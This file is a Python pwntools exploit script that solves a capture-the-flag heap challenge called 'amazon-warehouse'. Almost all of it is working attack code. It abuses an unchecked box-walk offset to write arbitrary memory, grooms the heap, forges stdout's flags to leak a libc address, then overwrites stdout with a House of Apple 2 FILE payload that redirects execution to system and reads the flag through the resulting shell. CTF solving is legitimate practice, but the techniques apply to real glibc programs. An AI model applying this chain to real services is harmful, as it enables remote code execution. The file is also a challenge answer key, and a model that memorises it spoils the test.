#!/usr/bin/env python3
"""Solver for amazon-warehouse.

The "parse all boxes" menu walks a linked list of `Box` structs starting from a
fixed global (`local_box_A`, pinned at a known image offset by its own ELF
section). Each hop advances the cursor by `next_box_offset` *bytes* with no
bounds check, and at every stop the program will `fgets(box->buf, box->sz, ...)`
-- so a crafted chain of offsets turns into an arbitrary relative write with a
controlled length and destination.

Grooming a few heap allocations (menu 1) and one free (menu 3) lines the heap up
so the walk lands on a forged stdout FILE struct. We first flip stdout's flags to
`0xfbad3887` to make the next write leak a libc pointer, then replay a full
House of Apple 2 FILE payload over `_IO_2_1_stdout_` / `_IO_wfile_jumps` so the
next stdout operation calls `system`. The large `offs` table below is a snapshot
of the stdout + wide-data + rtld region with the libc-relative words relocated to
the leaked base, leaving only the vtable/handler words we actually hijack.

The binary ships its own `libc.so.6` and `ld-2.39.so` (RUNPATH=.), so the
offsets are fixed regardless of the host.

Usage:
    python3 solve.py                 # local instance on 127.0.0.1:22029
    python3 solve.py HOST PORT       # remote instance
"""

import re
import sys
import time
from pathlib import Path

from pwncli import io_file

from pwn import ELF, context, log, p64, remote

DISTRIB = Path(__file__).resolve().parent.parent / "distrib"

elf = ELF(str(DISTRIB / "amazon"))
libc = ELF(str(DISTRIB / "libc.so.6"))
context.binary = elf
context.log_level = "info"

HOST = sys.argv[1] if len(sys.argv) >= 3 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 22029


def set_first_offset(offset):
    p.recvuntil(b"define first box offset > ")
    p.sendline(str(offset).encode())


def menu_select(choice):
    p.recvuntil(b"option > ")
    p.sendline(choice.encode())


def allocate_box(count, sz, next_offset, content):
    menu_select("1")
    p.recvuntil(b"> ")
    p.sendline(str(count).encode())
    p.recvuntil(b"> ")
    p.sendline(str(next_offset).encode())
    p.recvuntil(b"> ")
    p.sendline(str(sz).encode())
    p.recvuntil(b"enter box content > ")
    p.sendline(content)


def parse_boxes():
    menu_select("2")


def delete_box():
    menu_select("3")


def solve_once():
    global p
    p = remote(HOST, PORT)

    # Seed the walk far into the heap, then groom allocations so a later parse lands
    # on memory we can turn into a forged stdout.
    p.sendline(b"A")
    set_first_offset(0x40000000)
    allocate_box(0x01, 0xB0, 0x100, p64(0x4141414141414141))
    allocate_box(0x1000000 // 2, 0xD0, 0x100, p64(0x4141414141414141))
    allocate_box(0x01, 0xD0, 0x18, p64(0x4141414141414141))
    allocate_box(0x01, 0x500, 0x800, p64(0xFACE0FF5))
    delete_box()
    allocate_box(0x01, 0x1000, 0x100, p64(0x4141414141414141))

    # First parse: overwrite stdout's flags so the next write leaks a libc pointer.
    parse_boxes()
    p.recvuntil(b"empty box found, enter contents > ")
    # Let the grooming/parse settle so the forged stdout dump is the first thing we
    # read back; otherwise the leak can race with trailing menu text.
    time.sleep(0.5)
    p.sendline(b"C" * 0x670 + p64(0xFBAD3887) + b"B" * 23)
    leak = int.from_bytes(p.recv(8), "little")
    log.info("leak = %#x", leak)
    libc.address = leak - 0x205644
    log.info("libc base = %#x", libc.address)
    if libc.address & 0xFFF:
        raise ValueError("misaligned libc leak")

    # Second parse: replay a House of Apple 2 FILE payload over stdout.
    parse_boxes()
    file = io_file.IO_FILE_plus_struct()
    # Mutates `file` in place into a House of Apple 2 payload; the return value
    # (a ready-made chunk layout) is unused here because we drive the write
    # ourselves through the box walk below.
    file.house_of_apple2_execmd_when_do_IO_operation(
        libc.sym["_IO_2_1_stdout_"], libc.sym["_IO_wfile_jumps"], libc.sym["system"]
    )
    file._lock = libc.sym["_IO_2_1_stdout_"] + 0x500

    p.recvuntil(b"empty box found, enter contents > ")

    offs = [
        (2117440, True),
        (2117440, True),
        (94713741649056, False),
        (94713741649056, False),
        (2117472, True),
        (2117472, True),
        (2117488, True),
        (2117488, True),
        (2117504, True),
        (2117504, True),
        (2117520, True),
        (2117520, True),
        (2117536, True),
        (2117536, True),
        (2117552, True),
        (2117552, True),
        (2117568, True),
        (2117568, True),
        (2117584, True),
        (2117584, True),
        (2117600, True),
        (2117600, True),
        (2117616, True),
        (2117616, True),
        (2117632, True),
        (2117632, True),
        (2117648, True),
        (2117648, True),
        (2117664, True),
        (2117664, True),
        (2117680, True),
        (2117680, True),
        (2117696, True),
        (2117696, True),
        (2117712, True),
        (2117712, True),
        (2117728, True),
        (2117728, True),
        (2117744, True),
        (2117744, True),
        (2117760, True),
        (2117760, True),
        (2117776, True),
        (2117776, True),
        (2117792, True),
        (2117792, True),
        (2117808, True),
        (2117808, True),
        (2117824, True),
        (2117824, True),
        (2117840, True),
        (2117840, True),
        (2117856, True),
        (2117856, True),
        (2117872, True),
        (2117872, True),
        (2117888, True),
        (2117888, True),
        (2117904, True),
        (2117904, True),
        (2117920, True),
        (2117920, True),
        (2117936, True),
        (2117936, True),
        (2117952, True),
        (2117952, True),
        (2117968, True),
        (2117968, True),
        (2117984, True),
        (2117984, True),
        (2118000, True),
        (2118000, True),
        (2118016, True),
        (2118016, True),
        (2118032, True),
        (2118032, True),
        (2118048, True),
        (2118048, True),
        (2118064, True),
        (2118064, True),
        (2118080, True),
        (2118080, True),
        (2118096, True),
        (2118096, True),
        (2118112, True),
        (2118112, True),
        (2118128, True),
        (2118128, True),
        (2118144, True),
        (2118144, True),
        (2118160, True),
        (2118160, True),
        (2118176, True),
        (2118176, True),
        (2118192, True),
        (2118192, True),
        (2118208, True),
        (2118208, True),
        (2118224, True),
        (2118224, True),
        (2118240, True),
        (2118240, True),
        (2118256, True),
        (2118256, True),
        (2118272, True),
        (2118272, True),
        (2118288, True),
        (2118288, True),
        (2118304, True),
        (2118304, True),
        (2118320, True),
        (2118320, True),
        (2118336, True),
        (2118336, True),
        (2118352, True),
        (2118352, True),
        (2118368, True),
        (2118368, True),
        (2118384, True),
        (2118384, True),
        (2118400, True),
        (2118400, True),
        (0, False),
        (16, False),
        (2116288, True),
        (0, False),
        (1, False),
        (2147549184, False),
        (2147549184, False),
        (718464, True),
        (1890874, True),
        (1890874, True),
        (140731695001521, False),
        (140731695001477, False),
        (0, False),
        (1, False),
        (2, False),
        (2146968, True),
        (0, False),
        (18446744073709551615, False),
        (1922784, True),
        (0, False),
        (2100768, True),
        (2102528, True),
        (2102848, True),
        (2100544, True),
        (2101952, True),
        (2101856, True),
        (0, False),
        (2102656, True),
        (2102400, True),
        (2100384, True),
        (2102752, True),
        (2101760, True),
        (2101568, True),
        (1784000, True),
        (1780160, True),
        (1781696, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (1890872, True),
        (0, False),
        (0, False),
        (0, False),
        (2118880, True),
        (0, False),
        (0, False),
        (0, False),
        (4222427270, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (2119104, True),
        (2, False),
        (18446744073709551615, False),
        (0, False),
        (2123520, True),
        (18446744073709551615, False),
        (0, False),
        (2115296, True),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (0, False),
        (2109488, True),
    ]

    pl = b""
    for off, relative in offs:
        pl += p64(libc.address + off if relative else off)

    pl += file.__bytes__()
    pl += p64(libc.sym["_IO_2_1_stderr_"])
    pl += p64(libc.sym["_IO_2_1_stdout_"])
    pl += p64(libc.sym["_IO_2_1_stdin_"])
    pl += p64(libc.sym["_rtld_global"])

    p.sendline(pl)
    p.sendline(b"cat flag.txt")
    out = p.recvall(timeout=5).decode(errors="replace")
    match = re.search(r"CYBLTZ2026\{[^}]*\}", out)
    if not match:
        raise ValueError("no flag in output")
    return match.group(0)


for attempt in range(1, 11):
    try:
        print(solve_once())
        break
    except (EOFError, ValueError) as err:
        log.warning("attempt %d failed (%s); reconnecting", attempt, err)
        try:
            p.close()
        except NameError:
            pass
else:
    log.failure("exhausted retries without a clean libc leak")
    sys.exit(1)
